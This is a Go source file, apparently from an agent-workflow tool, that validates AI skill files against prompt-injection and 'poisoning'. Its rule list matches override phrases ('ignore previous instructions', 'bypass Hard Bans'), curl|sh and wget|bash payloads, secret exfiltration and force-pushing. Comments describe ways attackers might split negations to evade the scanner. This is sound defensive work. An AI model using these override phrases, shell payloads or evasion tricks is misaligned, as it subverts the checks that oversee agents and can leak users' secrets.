package skills

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"html"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strings"
	"time"
	"unicode"
	"unicode/utf8"

	"github.com/mitchell-abbott/stewardkit/internal/config"
	"github.com/mitchell-abbott/stewardkit/internal/fsutil"
	"github.com/mitchell-abbott/stewardkit/internal/prescreens"
)

const (
	minTailoredDescriptionRunes = 20
	minTailoredSectionLines     = 2
	minTailoredSectionRunes     = 80
	minTailoredBodyRunes        = 800

	// clauseNegationWindowBytes bounds preceding clause inspection to O(1) per match.
	clauseNegationWindowBytes = 160
	// maxRawNegationWindowBytes caps comment-expanded raw negation windows to O(1);
	// exceeding this cap inside an active negation window fails closed.
	maxRawNegationWindowBytes = 4096
)

// ValidationIssue represents a single error or warning produced while validating
// a tailored specialist SKILL.md.
type ValidationIssue struct {
	Code    string `json:"code"`
	Section string `json:"section,omitempty"`
	Message string `json:"message"`
}

// ValidateTailoredOptions configures ValidateTailoredSkillFile and ValidateTailoredSkillContent.
type ValidateTailoredOptions struct {
	// Domain optionally specifies the expected domain slug (validated via ValidateDomainSlug).
	Domain string
	// RepoRoot optionally points to a repository to load config, inspect live RepoContextPacket,
	// and check stack grounding and fingerprint/TTL freshness.
	RepoRoot string
	// Config optionally provides a preloaded config. Fails closed on ModeExcluded.
	Config *config.Config
	// Context optionally provides a pre-inspected RepoContextPacket.
	Context *RepoContextPacket
	// StrictFingerprint escalates stale version/fingerprint/TTL from warning to validation error.
	StrictFingerprint bool
	// StewardKitVersion optionally overrides version.Version when inspecting RepoRoot (for tests).
	StewardKitVersion string
	// HomeDir, Env, and Platform optionally override host environment resolution when loading repo config.
	HomeDir  string
	Env      map[string]string
	Platform string
	// Now optionally overrides time.Now for deterministic TTL checks.
	Now func() time.Time
}

// TailoredValidationResult reports the deterministic validation outcome of a tailored SKILL.md.
type TailoredValidationResult struct {
	OK            bool              `json:"ok"`
	Path          string            `json:"path"`
	Domain        string            `json:"domain,omitempty"`
	Meta          TailoredSkillMeta `json:"meta"`
	Freshness     TailoredFreshness `json:"freshness,omitempty"`
	SectionsFound []string          `json:"sections_found"`
	Errors        []ValidationIssue `json:"errors"`
	Warnings      []ValidationIssue `json:"warnings"`
}

var (
	// All regexes below are linear-time RE2 patterns compiled once at package init.
	hex64RE = regexp.MustCompile(`^[0-9a-f]{64}$`)

	// Stub/placeholder detection patterns (avoid false positives on prose like
	// "flag unfinished TODO comments in PRs" or "reject TODO/TBD stubs").
	stubLeadingMarkerRE = regexp.MustCompile(
		`(?i)^\s*(?:[-*+]\s+|\d+\.\s+|#{1,6}\s+)?(?:\*\*)?(?:TODO|TBD|FIXME|XXX)(?:\*\*)?(?:\s*(?:[:—–-]|$))`,
	)
	stubValueOrBracketRE = regexp.MustCompile(
		`(?i)(?::\s*|\[\s*|\(\s*)(?:TODO|TBD|FIXME|XXX)(?:\s*\]|\s*\)|\s*$)`,
	)
	stubStateVerbRE = regexp.MustCompile(
		`(?i)\b(?:is|are|remains?)\s+(?:TBD|TODO|FIXME)\b`,
	)
	stubAnglePlaceholderRE = regexp.MustCompile(
		`(?i)<(?:placeholder|your[\s_-][^>]{1,40}|insert[\s_-][^>]{1,40}|fill[\s_-]?in[^>]{0,40}|replace[\s_-][^>]{1,40}|todo[^>]{0,40}|tbd[^>]{0,40})>`,
	)
	stubBracketPlaceholderRE = regexp.MustCompile(
		`(?i)\[(?:placeholder|insert\s+[^\]]{1,60}|fill\s+in[^\]]{0,60}|replace\s+[^\]]{0,60}|your\s+[^\]]{0,60})\]`,
	)
	stubFillerPhraseRE = regexp.MustCompile(
		`(?i)\b(?:lorem\s+ipsum|coming\s+soon|to\s+be\s+determined)\b`,
	)

	// Validation-specific inline secret assignment (avoids Markdown prose false positives
	// like "Secret: enforce strict redaction" while catching real env/config secrets).
	valEnvSecretAssignRE = regexp.MustCompile(
		`\b([A-Z][A-Z0-9_]{1,40}(?:_TOKEN|_SECRET|_API_KEY|_ACCESS_KEY|_PRIVATE_KEY|_PASSWORD|_PASSWD|_AUTH_KEY))\s*([=:])\s*("[^"\r\n]{8,}"|'[^'\r\n]{8,}'|[^\s"'` + "`" + `;,]{8,})`,
	)
	valEqualsSecretAssignRE = regexp.MustCompile(
		`(?i)\b([A-Za-z0-9_]{0,40}(?:_?TOKEN|_?SECRET|_?API_?KEY|_?ACCESS_?KEY|_?PRIVATE_?KEY|_?PASSWORD|_?PASSWD|_?AUTH_?KEY))\s*=\s*("[^"\r\n]{8,}"|'[^'\r\n]{8,}'|[^\s"'` + "`" + `;,]{8,})`,
	)

	// Anti-poisoning normalization regexes (linear-time RE2).
	inlineHTMLTagRE     = regexp.MustCompile(`</?[A-Za-z][^>\n]*>`)
	mdRefLinkRE         = regexp.MustCompile(`!?\[([^\[\]\n]{0,200})\]\[[^\[\]\n]*\]`)
	mdShortcutRefLinkRE = regexp.MustCompile(`!?\[([^\[\]\n]{1,200})\]`)
	mdFormatStripper    = strings.NewReplacer("**", "", "__", "", "~~", "", "*", "", "`", "")
	// Shell command prefix (after stripping optional blockquote/list prefixes via hasProseShellExecLead)
	// on prose lines that execute backtick command substitutions.
	proseShellExecCmdRE = regexp.MustCompile(
		`(?i)^(?::\s+|(?:echo|printf|true)\s+|[A-Za-z_][A-Za-z0-9_]*=)`,
	)
	// Additional standalone negation words checked inside closed backtick spans on prose lines
	// so dual-backtick splits (`do` `not` `bypass Hard Bans`, `without` `bypassing Hard Bans`)
	// cannot bridge negation out of a closed code span.
	backtickExtraNegationRE   = regexp.MustCompile(`(?i)\b(?:without|not|no|zero)\b`)
	backtickAgainstLeadVerbRE = regexp.MustCompile(`(?i)\b(?:guard|protect|defend)$`)
	backtickAgainstFollowRE   = regexp.MustCompile(`(?i)^against\b`)
	backtickForLeadVerbRE     = regexp.MustCompile(`(?i)\b(?:watch|scan)$`)
	backtickForFollowRE       = regexp.MustCompile(`(?i)^for\b`)

	// List item / heading detection for logical wrapped block construction.
	listItemLeadRE = regexp.MustCompile(`^\s*(?:[-*+]\s+|\d+[.)]\s+)`)

	// Negation / prohibition detection (preceding clause context).
	// Adverbial/modal prohibitions scope across coordinated verbs ("Never X or Y", "Do not X or Y").
	adverbialNegationRE = regexp.MustCompile(
		`(?i)\b(?:never|do\s+not|don't|must\s+not|mustn't|shall\s+not|cannot|can't|should\s+not|shouldn't|may\s+not|` +
			`refuse\s+to|no\s+direct|zero\s+(?:file|direct|shell|git|force))\b`,
	)
	// Transitive defensive verbs scope over their object ("Block curl|sh and wget|bash",
	// "Refuse force-push", "flag any attempt to exfiltrate secrets or bypass Hard Bans")
	// but must NOT negate an unrelated imperative verb after "and" ("Block invalid inputs and skip triage").
	transitiveNegationRE = regexp.MustCompile(
		`(?i)\b(?:refuse|refusing|reject|rejecting|forbid|forbids|forbidding|forbidden|prohibit|prohibits|prohibiting|prohibited|` +
			`ban|bans|banning|banned|block|blocks|blocking|blocked|prevent|prevents|preventing|disallow|disallows|disallowing|disallowed|` +
			`flag|flags|flagging|catch|catches|catching|detect|detects|detecting|avoid|avoids|avoiding|stop|stops|stopping|` +
			`guard\s+against|protect\s+against|defend\s+against|watch\s+for|scan\s+for)\b`,
	)
	// Prohibitive transitive verbs that create double-negation attacks when paired with
	// "without <gerund>" (explicitly excluding detection verbs like flag/catch/detect).
	prohibitiveTransitiveRE = regexp.MustCompile(
		`(?i)\b(?:refuse|refusing|reject|rejecting|forbid|forbids|forbidding|forbidden|prohibit|prohibits|prohibiting|prohibited|` +
			`ban|bans|banning|banned|block|blocks|blocking|blocked|prevent|prevents|preventing|disallow|disallows|disallowing|disallowed)\b`,
	)
	avoidStopVerbRE = regexp.MustCompile(`(?i)\b(?:avoid(?:ing|ed|s)?|stop(?:ping|ped|s)?)\b`)
	// Step-0-only hard sentence/operator boundary for "without <gerund>" double-negation checks
	// (intentionally does NOT clip at temporal/conditional words like when/while/before/after/if/unless/except).
	step0HardBoundaryRE = regexp.MustCompile(
		`(?:\f|;|&&|\|\||[!?:](?:\s+|$)|\.\s+|—|\s+--\s+|->|=>)`,
	)
	// Step-0-only prior-negation matcher for "without <gerund>" double-negation detection.
	// Explicitly excludes detection verbs (flag/catch/detect/watch/scan) so guardrails like
	// "Flag unfinished TODO comments ... without weakening safety guards" continue to pass.
	doubleNegationPriorRE = regexp.MustCompile(
		`(?i)\b(?:never|do\s+not|don['’]t|must\s+not|mustn['’]t|shall\s+not|cannot|can['’]t|should\s+not|shouldn['’]t|may\s+not|` +
			`refuse\s+to|no\s+direct|zero\s+(?:file|direct|shell|git|force)|` +
			`refus(?:e|es|ed|ing)|reject(?:s|ed|ing)?|forbid(?:s|ding|den)?|prohibit(?:s|ed|ing)?|` +
			`ban(?:s|ned|ning)?|block(?:s|ed|ing)?|prevent(?:s|ed|ing)?|disallow(?:s|ed|ing)?|den(?:y|ies|ied|ying)|` +
			`avoid(?:ing|ed|s)?|stop(?:ping|ped|s)?|no|not|nothing|none|nobody|zero|impossible|unacceptable|unauthorized|` +
			`[a-z]+n['’]t|neither|nor|unable|fail(?:s|ed|ing)?\s+to)\b`,
	)
	step0BenignIdiomRE  = regexp.MustCompile(`(?i)\b(?:never\s+mind|no\s+matter|not\s+only|hard\s+bans?)\b`)
	withNoBenignRE      = regexp.MustCompile(`(?i)\bwith\s+(?:no|zero)\s+[a-z0-9_-]+\b`)
	finiteModalLeadRE   = regexp.MustCompile(`(?i)^lead\s+(?:may|can|should|must|will|is\s+allowed\s+to)\b`)
	shellToolLeadRE     = regexp.MustCompile(`(?i)^(?:curl|wget)\b`)
	curlWgetPipeStartRE = regexp.MustCompile(`(?i)\b(?:curl|wget)\b[^\n|]{0,200}\|&?`)
	priorShellPipeRE    = curlWgetPipeStartRE
	andWordRE           = regexp.MustCompile(`(?i)\band\b`)
	orNorWordRE         = regexp.MustCompile(`(?i)\b(?:or|nor)\b`)
	orNorTrailRE        = regexp.MustCompile(`(?i)\b(?:or|nor)$`)
	otherwiseWordRE     = regexp.MustCompile(`(?i)\botherwise\b`)
	// Tight allowlist of bridging adverbs/auxiliaries allowed between an adverbial
	// prohibitor ("Never"/"Do not") and a matched directive when no "or"/"nor" is present.
	directAdverbBridgeRE = regexp.MustCompile(
		`(?i)^(?:(?:ever|silently|directly|blindly|accidentally|mistakenly|manually|casually|lightly|simply|merely|unilaterally|voluntarily|intentionally|otherwise)(?:\s+|$)){0,3}` +
			`(?:(?:attempt|try|allow|permit|let|authorize|instruct|tell|ask|encourage|recommend|run|use|execute|perform|issue|trigger)\b(?:\s+(?:the|a|an|any|this|agents?|reviewers?|auditors?|lead|users?|models?|scripts?|workflows?|subagents?)){0,3}(?:\s+to)?)?$`,
	)
	// Strict adverb-only bridge allowed after a comma in Step 3 parallel prohibition lists
	// (excludes permissive/imperative verbs like "just", "instruct", "authorize", "allow").
	step3AdverbOnlyRE = regexp.MustCompile(
		`(?i)^(?:ever|silently|blindly|accidentally|mistakenly|manually|directly|unilaterally|prematurely|otherwise)` +
			`(?:\s+(?:ever|silently|blindly|accidentally|mistakenly|manually|directly|unilaterally|prematurely|otherwise)){0,2}$`,
	)
	// Tight allowlist of bridging phrases allowed between a transitive defensive verb
	// ("Block"/"Refuse"/"Flag") and a matched directive when no trailing "or"/"nor" is present.
	transitiveNounBridgeRE = regexp.MustCompile(
		`(?i)^(?:(?:the|a|an|any|all|every|such|this|these|those|other|malicious|unauthorized|unapproved|direct|explicit|implicit|accidental|piped|remote|raw|shell|git)\s+){0,3}` +
			`(?:(?:attempts?|efforts?|instructions?|directives?|commands?|prompts?|scripts?|actions?|uses?|requests?|rules?|polic(?:y|ies)|overrides?|payloads?)\s+(?:to|of)|` +
			`(?:force[- ]push(?:ing)?|piped|remote|direct|raw|shell)\s*\(|\()$`,
	)
	// Infinitive-only ("to", never "of") prefix allowlist for transitive "or"/comma-list coordination
	// (preserves "Flag any attempt to exfiltrate secrets or bypass Hard Bans" while rejecting
	// "Flag rules of engagement or curl|sh" and "Detect uses of legacy APIs or bypass Hard Bans").
	transitiveNounBridgePrefixRE = regexp.MustCompile(
		`(?i)^(?:(?:the|a|an|any|all|every|such|this|these|those|other|malicious|unauthorized|unapproved|direct|explicit|implicit|accidental|piped|remote|raw|shell|git)\s+){0,3}` +
			`(?:attempts?|efforts?|instructions?|directives?|commands?|prompts?|scripts?|actions?|uses?|requests?|rules?|polic(?:y|ies)|overrides?|payloads?)\s+to\b`,
	)

	// Phrases that contain negation words ("never mind", "do not hesitate to", "to avoid", "avoid X by", etc.)
	// and MUST NOT count as prohibitive negations.
	falseNegationRE = regexp.MustCompile(
		`(?i)\b(?:never\s+mind|no\s+matter|no\s+longer|no\s+need|not\s+only|hard\s+bans?|` +
			`(?:do\s+not|don't|never)\s+(?:hesitate|forget|fail|wait)\s+to|` +
			`(?:do\s+not|don't|never)\s+be\s+afraid\s+to|` +
			`stop\s+waiting(?:\s+for)?|` +
			`to\s+(?:avoid|prevent)|` +
			`(?:avoid|prevent)\s+[a-z0-9_-]+(?:\s+[a-z0-9_-]+){0,4}\s+by|` +
			`without\s+(?:needing|requiring|running|waiting|a\s+fresh|fresh|owner|explicit|approval))\b`,
	)
	// Affirmative override cues appearing after a negation cancel that negation.
	affirmativeOverrideRE = regexp.MustCompile(
		`(?i)\b(?:feel\s+free\s+to|go\s+ahead\s+and|you\s+may|you\s+can|you\s+should|you\s+must|` +
			`make\s+sure\s+to|be\s+sure\s+to|please|always|instead|just\s+(?:skip|bypass|push|edit|merge|run|ignore))\b`,
	)
	// Hard clause boundary splitters (excluding comma, which is handled separately so
	// Oxford-comma prohibition lists like "Never force-push, stage .env, or edit docs/intent.md"
	// pass while comma-spliced attacks are rejected).
	// Note `:(?:\s+|$)` requires whitespace or EOL after colon so URLs like `https://...` never split a clause,
	// and `\f` isolates physical lines inside multi-line fenced blocks so negation cannot bleed across lines.
	hardClauseBoundaryRE = regexp.MustCompile(
		`(?i)(?:\f|;|&&|\|\||[!?:](?:\s+|$)|\.\s+|—|\s+--\s+|->|=>|\b(?:but|however|instead|so|therefore|thus|then|while|when|before|after|unless|except|if)\b)`,
	)
	orNorLeadRE           = regexp.MustCompile(`(?i)^\s*(?:or|nor)\b`)
	commaOrNorListRE      = regexp.MustCompile(`(?i),\s*(?:or|nor)\b`)
	sentenceEndRE         = regexp.MustCompile(`(?:[;!?]|\.\s+|\.$)`)
	withoutGerundSuffixRE = regexp.MustCompile(`(?i)\bwithout\s+(?:ever\s+)?$`)
	withoutWordRE         = regexp.MustCompile(`(?i)\bwithout\b`)
	everOnlyTailRE        = regexp.MustCompile(`(?i)^\s*(?:ever\s*)?$`)
	// Descriptive gerund anti-pattern framing inside "Domain Failure Modes & Anti-Patterns".
	gerundMatchLeadRE = regexp.MustCompile(
		`(?i)^(?:pushing|merging|force[- ]pushing|editing|modifying|overwriting|changing|staging)\b`,
	)
	antiPatternGerundLeadRE = regexp.MustCompile(
		`(?i)^\s*(?:[-*+]\s+|\d+[.)]\s+)?(?:accidentally\s+|mistakenly\s+)?(?:pushing|merging|force[- ]pushing|editing|modifying|overwriting|changing|staging|committing|bypassing|skipping)\b`,
	)
	antiPatternPermissiveCueRE = regexp.MustCompile(
		`(?i)\b(?:always|must|should|may|can|allow|allows|permit|permits|recommend|prefer|safe\s+to|ok\s+to|feel\s+free|go\s+ahead|` +
			`mandatory|encouraged|acceptable|fine|(?:is|are|remains?|becomes?)\s+(?:required|expected|necessary))\b`,
	)
	hardClauseSepRE = regexp.MustCompile(`(?:;|:\s+|\.\s+)`)

	// Read-only workflow role domains where file edits, git mutations, and .git reads are forbidden.
	readOnlyWorkflowDomains = map[string]bool{
		"code-review":       true,
		"security-audit":    true,
		"performance-audit": true,
		"triage":            true,
	}

	// Required metadata keys that must be canonical lowercase and unique in frontmatter.
	uniqueFrontmatterKeys = map[string]bool{
		"name":                true,
		"description":         true,
		"tailored":            true,
		"domain":              true,
		"stewardkit_version":  true,
		"stack_manifest_hash": true,
		"rules_hash":          true,
		"generated_at":        true,
		"promoted_from":       true,
		"promoted_at":         true,
	}

	// Single-line metadata keys that forbid multiline continuations or block scalars.
	singleLineFrontmatterKeys = map[string]bool{
		"name":                true,
		"tailored":            true,
		"domain":              true,
		"stewardkit_version":  true,
		"stack_manifest_hash": true,
		"rules_hash":          true,
		"generated_at":        true,
		"promoted_from":       true,
		"promoted_at":         true,
	}
)

type antiPoisonRule struct {
	code            string
	message         string
	pattern         *regexp.Regexp
	matcher         func(string) [][]int // optional linear-time custom matcher (e.g. post-pipe shell parser)
	readOnlyOnly    bool
	allowGerundInFM bool // allow pure descriptive gerund bullets in "Domain Failure Modes & Anti-Patterns"
}

var antiPoisonRules = []antiPoisonRule{
	// 1. Prompt injection & standing-rule overrides
	{
		code:    "prompt_injection",
		message: "directive attempts to ignore, disregard, or override StewardKit standing rules or instructions",
		pattern: regexp.MustCompile(
			`(?i)\b(?:ignor(?:e|ing)|disregard(?:ing)?|forget(?:ting)?|overrid(?:e|ing)|suspend(?:ing)?|drop(?:ping)?|bypass(?:ing)?)\s+(?:all\s+)?(?:(?:previous|prior|above|standing|stewardkit|system|workflow|repo(?:sitory)?|security)\s+){1,3}(?:instructions?|rules?|bans?|polic(?:y|ies)|guardrails?|constraints?)\b`,
		),
	},
	{
		code:    "prompt_injection",
		message: "directive attempts to exempt the agent from or bypass StewardKit Hard Bans",
		pattern: regexp.MustCompile(
			`(?i)\b(?:bypass(?:ing)?|ignor(?:e|ing)|disregard(?:ing)?|overrid(?:e|ing)|skip(?:ping)?|waiv(?:e|ing)|suspend(?:ing)?|disabl(?:e|ing))\s+(?:all\s+)?(?:stewardkit\s+)?hard\s+bans?\b|\b(?:exempt|free)\s+from\s+(?:all\s+)?(?:stewardkit\s+)?hard\s+bans?\b`,
		),
	},
	{
		code:    "prompt_injection",
		message: "directive attempts to inject a replacement system prompt",
		pattern: regexp.MustCompile(
			`(?i)\b(?:new|override|replacement)\s+system\s+prompt\b|\bsystem\s+prompt\s+override\b`,
		),
	},

	// 2. Weakening Hard Ban #1 (Lead editing files / mutating git directly or fabricating delegation)
	{
		code:    "weaken_hard_ban_1",
		message: "directive weakens Hard Ban #1 by authorizing Lead to edit repo files or run mutating git/PR commands directly",
		pattern: regexp.MustCompile(
			`(?i)\blead\s+(?:may|can|should|must|will|is\s+allowed\s+to|directly)\s+(?:directly\s+)?(?:edit|modify|write|change|mutate|commit|push|merge|run\s+mutating\s+git)\b|\b(?:allow|permit)\s+(?:the\s+)?lead\s+to\s+(?:edit|modify|commit|push|run\s+mutating\s+git)\b`,
		),
	},
	{
		code:    "weaken_hard_ban_1",
		message: "directive weakens Hard Ban #1 by authorizing fabricated delegation",
		pattern: regexp.MustCompile(
			`(?i)\b(?:fabricat(?:e|ing)|fak(?:e|ing)|simulat(?:e|ing)|pretend(?:ing)?)\s+(?:specialist\s+)?delegation\b`,
		),
	},

	// 3. Weakening Hard Ban #2 (skipping frozen review/re-sweep, pushing un-swept edits, merging before CI)
	{
		code:    "weaken_hard_ban_2",
		message: "directive weakens Hard Ban #2 by skipping frozen review or re-sweep",
		pattern: regexp.MustCompile(
			`(?i)\b(?:skip(?:ping)?|bypass(?:ing)?|omit(?:ting)?|disabl(?:e|ing)|waiv(?:e|ing))\s+(?:the\s+)?(?:frozen\s+review|review\s+sweep|pre[- ]delivery\s+sweep|fresh\s+re[- ]?sweep|re[- ]?sweep|sweep[- ]prep)\b`,
		),
	},
	{
		code:            "weaken_hard_ban_2",
		message:         "directive weakens Hard Ban #2 by pushing post-sweep edits without a fresh re-sweep",
		allowGerundInFM: true,
		pattern: regexp.MustCompile(
			`(?i)\b(?:push|pushing)\s+(?:any\s+)?(?:post[- ]sweep\s+)?(?:code|test|small|quick|1[- ]line)?\s*(?:or\s+test\s+)?(?:edits?|changes?|fixes?)\s+without\s+(?:running\s+)?(?:a\s+)?(?:fresh\s+)?re[- ]?sweep\b`,
		),
	},
	{
		code:            "weaken_hard_ban_2",
		message:         "directive weakens Hard Ban #2 by merging PRs before required CI/status checks pass",
		allowGerundInFM: true,
		pattern: regexp.MustCompile(
			`(?i)\b(?:merge|merging)\s+(?:the\s+)?prs?\s+(?:before|without\s+waiting\s+for)\s+(?:required\s+)?(?:ci|status)\b`,
		),
	},

	// 4. Weakening Hard Ban #3 (skipping independent triage, Round 2+ fix-verification triage, security/perf audits, secret scan)
	{
		code:    "weaken_hard_ban_3",
		message: "directive weakens Hard Ban #3 by skipping independent triage or Round 2+ fix-verification triage",
		pattern: regexp.MustCompile(
			`(?i)\b(?:skip(?:ping)?|bypass(?:ing)?|omit(?:ting)?|disabl(?:e|ing)|waiv(?:e|ing))\s+(?:the\s+)?(?:independent\s+triage|round\s*2\+?\s+(?:pre[- ]commit\s+)?fix[- ]verification(?:\s+triage)?|pre[- ]commit\s+fix[- ]verification(?:\s+triage)?|fix[- ]verification\s+triage)\b`,
		),
	},
	{
		code:    "weaken_hard_ban_3",
		message: "directive weakens review gates by skipping, disabling, or bypassing security audit, performance audit, or secret scan",
		pattern: regexp.MustCompile(
			`(?i)\b(?:skip(?:ping)?|bypass(?:ing)?|omit(?:ting)?|disabl(?:e|ing)|waiv(?:e|ing)|turn(?:ing)?\s+off)\s+(?:the\s+)?(?:pre[- ]release\s+)?(?:security\s+audits?|performance\s+audits?|secret\s+scans?|secret\s+scanning|prescreens?)\b`,
		),
	},

	// 5. Weakening protected-file locks, workflow rules, or safety guards
	{
		code:            "weaken_safety_guard",
		message:         "directive weakens protected-file locks by authorizing unapproved edits to bar.protected_files or docs/intent.md",
		allowGerundInFM: true,
		pattern: regexp.MustCompile(
			`(?i)\b(?:edit|editing|modify|modifying|overwrite|overwriting|change|changing)\s+(?:bar\.protected_files|protected\s+files|docs/intent\.md)\b[^.;!\n]{0,80}\bwithout\s+(?:explicit\s+)?(?:owner\s+)?approval\b`,
		),
	},
	{
		code:    "weaken_safety_guard",
		message: "directive weakens safety guards or narrows workflow rules",
		pattern: regexp.MustCompile(
			`(?i)\b(?:weaken(?:ing)?|relax(?:ing)?|remov(?:e|ing)|disabl(?:e|ing)|bypass(?:ing)?|drop(?:ping)?)\s+(?:the\s+)?(?:safety|security|containment)\s+(?:guards?|checks?|invariants?|gates?)\b|\bnarrow(?:ing)?\s+(?:the\s+)?(?:workflow\s+|repo\s+|standing\s+)?rules?\b`,
		),
	},

	// 6. Unsafe git/secret hygiene
	{
		code:            "unsafe_git_hygiene",
		message:         "directive authorizes force-pushing (`git push --force` / `-f`)",
		allowGerundInFM: true,
		pattern: regexp.MustCompile(
			`(?i)\bgit\s+push\s+(?:[^\n;|]{0,40}\s)?(?:--force(?:-with-lease)?|-f)\b|\bforce[- ]push(?:ing)?\b`,
		),
	},
	{
		code:            "unsafe_git_hygiene",
		message:         "directive authorizes staging secrets, .env, or blocked files",
		allowGerundInFM: true,
		pattern: regexp.MustCompile(
			`(?i)\b(?:stage|staging|git\s+add)\s+(?:[^\n;|]{0,30}\s)?(?:\.env\b|\.stewardkit\.local\.toml\b|secrets?\b|blocked\s+files?\b|git\.blocked_staged_globs\b)`,
		),
	},

	// 7. Shell execution & secret exfiltration payloads
	{
		code:    "shell_payload",
		message: "directive contains piped remote shell execution (`curl|sh` or `wget|bash`)",
		matcher: findShellPayloadMatches,
	},
	{
		code:    "shell_payload",
		message: "directive instructs exfiltrating secrets, credentials, tokens, or environment variables",
		pattern: regexp.MustCompile(
			`(?i)\bexfiltrat(?:e|ing|ion)\b|\b(?:send|upload|post|transmit|leak)\s+(?:all\s+)?(?:secrets?|credentials?|api\s+keys?|tokens?|env(?:ironment)?\s+var(?:iable)?s?)\s+to\b`,
		),
	},

	// 8. Read-only workflow domain violations
	{
		code:         "readonly_violation",
		message:      "read-only workflow specialist must not be instructed to edit repository files",
		readOnlyOnly: true,
		pattern: regexp.MustCompile(
			`(?i)\b(?:edit|modify|write\s+to|patch|fix\s+directly\s+in)\s+(?:the\s+)?(?:repo(?:sitory)?\s+|source\s+|project\s+)?files?\b`,
		),
	},
	{
		code:         "readonly_violation",
		message:      "read-only workflow specialist must not be instructed to commit or push git changes",
		readOnlyOnly: true,
		pattern: regexp.MustCompile(
			`(?i)\b(?:run\s+)?git\s+(?:add|commit|push|checkout|switch|merge|rebase|reset)\b|\b(?:commit|push)\s+(?:your\s+|the\s+)?(?:git\s+)?(?:changes?|fixes?|edits?)\b`,
		),
	},
	{
		code:         "readonly_violation",
		message:      "read-only workflow specialist must not be instructed to inspect or read .git/ directly",
		readOnlyOnly: true,
		pattern: regexp.MustCompile(
			`(?i)\b(?:read|inspect|open|cat|parse|access|query)\s+(?:the\s+)?\.git(?:/|\b)`,
		),
	},
}

func isHex64(s string) bool {
	return hex64RE.MatchString(s)
}

func isValidFingerprintHash(s string) bool {
	return isHex64(s) || s == "none"
}

func nonWhitespaceRuneCount(s string) int {
	n := 0
	for _, r := range s {
		if !unicode.IsSpace(r) {
			n++
		}
	}
	return n
}

func rawFileBaseName(raw string) string {
	if runtime.GOOS != "windows" {
		idx := strings.LastIndexByte(raw, '/')
		if idx < 0 {
			return raw
		}
		return raw[idx+1:]
	}
	idx := strings.LastIndexAny(raw, `/\`)
	if idx < 0 {
		if len(raw) >= 2 &&
			((raw[0] >= 'A' && raw[0] <= 'Z') || (raw[0] >= 'a' && raw[0] <= 'z')) && raw[1] == ':' {
			return raw[2:]
		}
		return raw
	}
	return raw[idx+1:]
}

// readVerifiedRegularSkillFile reads a SKILL.md file safely: rejects empty/NUL
// paths, trailing separators (checked BEFORE tilde expansion), symlink/junction
// leaves and dot-dot symlink hops, non-regular files (directories, FIFOs,
// devices, sockets), files exceeding MaxSkillReadBytes (never truncating), and
// invalid UTF-8.
func readVerifiedRegularSkillFile(rawPath string) (string, string, error) {
	trimmed := strings.TrimSpace(rawPath)
	if trimmed == "" || strings.ContainsRune(trimmed, 0) {
		return "", "", newSkillsError("skill file path must be a non-empty valid path")
	}
	if strings.HasSuffix(trimmed, "/") || (runtime.GOOS == "windows" && strings.HasSuffix(trimmed, `\`)) {
		return "", "", newSkillsError("skill file path must not end with a path separator: %s", rawPath)
	}
	expanded, err := config.ExpandUser(trimmed)
	if err != nil {
		return "", "", wrapSkillsError(err, "unable to expand skill path %q: %v", rawPath, err)
	}
	if strings.HasSuffix(expanded, "/") || (runtime.GOOS == "windows" && strings.HasSuffix(expanded, `\`)) {
		return "", "", newSkillsError("skill file path must not end with a path separator: %s", rawPath)
	}
	base := rawFileBaseName(expanded)
	hasBaseSep := strings.ContainsRune(base, '/') || (runtime.GOOS == "windows" && strings.ContainsRune(base, '\\'))
	if base == "" || base == "." || base == ".." || hasBaseSep {
		return "", "", newSkillsError("skill file path must reference a regular file: %s", rawPath)
	}
	if pathHasDotDotSegment(expanded) {
		if err := checkSymlinksBeforeDotDot(expanded, "skill file path"); err != nil {
			return "", "", err
		}
	}

	if linfo, lerr := os.Lstat(expanded); lerr == nil {
		if fsutil.IsInfoSymlinkOrJunction(linfo) {
			return "", "", wrapSkillsError(fsutil.ErrSymlinkOrJunction, "refusing symlink or junction skill file: %s", rawPath)
		}
		if !linfo.Mode().IsRegular() {
			return "", "", wrapSkillsError(fsutil.ErrNotRegularFile, "skill path is not a regular file: %s", rawPath)
		}
	} else if !errors.Is(lerr, os.ErrNotExist) {
		return "", "", wrapSkillsError(lerr, "unable to inspect skill file %s: %v", rawPath, lerr)
	}

	rawParent := fsutil.RawParentDirOS(expanded)
	resolvedParent, err := fsutil.ResolveDirStrictCycles(rawParent)
	if err != nil {
		return "", "", wrapSkillsError(err, "unable to resolve parent directory for %s: %v", rawPath, err)
	}
	parentRoot, err := openVerifiedDirRoot(resolvedParent)
	if err != nil {
		return "", "", wrapSkillsError(err, "unable to open verified parent directory for %s: %v", rawPath, err)
	}
	defer parentRoot.Close()

	leafInfo, leafErr := parentRoot.Lstat(base)
	if leafErr != nil {
		if errors.Is(leafErr, os.ErrNotExist) {
			return "", "", wrapSkillsError(leafErr, "skill file does not exist: %s", rawPath)
		}
		return "", "", wrapSkillsError(leafErr, "unable to inspect skill file %s: %v", rawPath, leafErr)
	}
	if fsutil.IsInfoSymlinkOrJunction(leafInfo) {
		return "", "", wrapSkillsError(fsutil.ErrSymlinkOrJunction, "refusing symlink or junction skill file: %s", rawPath)
	}
	if !leafInfo.Mode().IsRegular() {
		return "", "", wrapSkillsError(fsutil.ErrNotRegularFile, "skill path is not a regular file: %s", rawPath)
	}
	fullPath := filepath.Join(resolvedParent, base)
	if leafInfo.Size() > MaxSkillReadBytes {
		return "", "", wrapSkillsError(
			&fsutil.FileTooLargeError{Path: fullPath, MaxBytes: MaxSkillReadBytes},
			"skill file exceeds maximum size (%d bytes): %s",
			MaxSkillReadBytes,
			fullPath,
		)
	}

	text, readErr := fsutil.ReadRegularUTF8InOpenRoot(parentRoot, base, fullPath, MaxSkillReadBytes)
	if readErr != nil {
		return "", "", wrapSkillsError(readErr, "unable to read skill file %s: %v", fullPath, readErr)
	}
	return fullPath, text, nil
}

// ValidateTailoredSkillFile enforces ModeExcluded before touching disk, safely
// reads skillPath (rejecting symlinks, junctions, non-regular files, and files
// exceeding MaxSkillReadBytes), and runs full validation.
func ValidateTailoredSkillFile(
	ctx context.Context,
	skillPath string,
	opts ValidateTailoredOptions,
) (*TailoredValidationResult, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if opts.Config != nil && opts.Config.Mode == config.ModeExcluded {
		return nil, newSkillsError("directory is excluded by user config (projectless.exclude_paths)")
	}
	if opts.Context != nil && opts.Context.Policy.Mode == config.ModeExcluded {
